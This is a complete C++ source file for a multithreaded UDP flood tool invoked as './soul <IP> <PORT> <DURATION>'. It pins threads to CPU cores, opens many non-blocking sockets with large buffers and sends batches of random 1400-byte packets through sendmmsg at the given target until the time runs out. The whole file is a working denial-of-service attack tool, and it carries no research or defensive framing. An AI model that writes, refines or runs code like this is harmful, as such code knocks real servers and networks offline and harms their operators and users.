#define _GNU_SOURCE
#include <iostream>
#include <vector>
#include <thread>
#include <arpa/inet.h>
#include <unistd.h>
#include <cstring>
#include <chrono>
#include <sys/socket.h>
#include <sched.h>
#include <random>
#include <fcntl.h>

using namespace std;

#define PACKET_SIZE 1400
#define BATCH_SIZE 4096
#define SOCKETS_PER_THREAD 4
#define THREADS_PER_CORE 60
#define SOCKET_BUFFER_MB 16

thread_local mt19937 rng(chrono::steady_clock::now().time_since_epoch().count());
thread_local uniform_int_distribution<int> dist(0, 255);

void attack(string ip, int port, int duration, int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    int cores = sysconf(_SC_NPROCESSORS_ONLN);
    CPU_SET(core_id % cores, &cpuset);
    sched_setaffinity(0, sizeof(cpu_set_t), &cpuset);

    vector<int> socks;
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
        if (sock < 0) continue;
        int sndbuf = SOCKET_BUFFER_MB * 1024 * 1024;
        setsockopt(sock, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        fcntl(sock, F_SETFL, fcntl(sock, F_GETFL) | O_NONBLOCK);
        int reuse = 1;
        setsockopt(sock, SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));
        socks.push_back(sock);
    }
    if (socks.empty()) return;

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(port);
    addr.sin_addr.s_addr = inet_addr(ip.c_str());

    struct mmsghdr msgs[BATCH_SIZE];
    struct iovec iovecs[BATCH_SIZE];
    char buffers[BATCH_SIZE][PACKET_SIZE];
    for (int i = 0; i < BATCH_SIZE; i++) {
        for (int j = 0; j < PACKET_SIZE; j++)
            buffers[i][j] = (char)dist(rng);
        iovecs[i].iov_base = buffers[i];
        iovecs[i].iov_len = PACKET_SIZE;
        msgs[i].msg_hdr.msg_iov = &iovecs[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
        msgs[i].msg_hdr.msg_name = &addr;
        msgs[i].msg_hdr.msg_namelen = sizeof(addr);
    }

    auto end_time = chrono::steady_clock::now() + chrono::seconds(duration);
    int sock_idx = 0;
    while (chrono::steady_clock::now() < end_time) {
        int sock = socks[sock_idx % socks.size()];
        sendmmsg(sock, msgs, BATCH_SIZE, MSG_NOSIGNAL);
        sock_idx++;
    }
    for (int sock : socks) close(sock);
}

int main(int argc, char *argv[]) {
    if (argc != 4) {
        cerr << "Usage: ./soul <IP> <PORT> <DURATION>" << endl;
        return 1;
    }
    string ip = argv[1];
    int port = atoi(argv[2]);
    int duration = atoi(argv[3]);
    int cores = sysconf(_SC_NPROCESSORS_ONLN);
    int total_threads = cores * THREADS_PER_CORE;
    vector<thread> threads;
    for (int i = 0; i < total_threads; i++)
        threads.emplace_back(attack, ip, port, duration, i);
    for (auto &t : threads) t.join();
    return 0;
}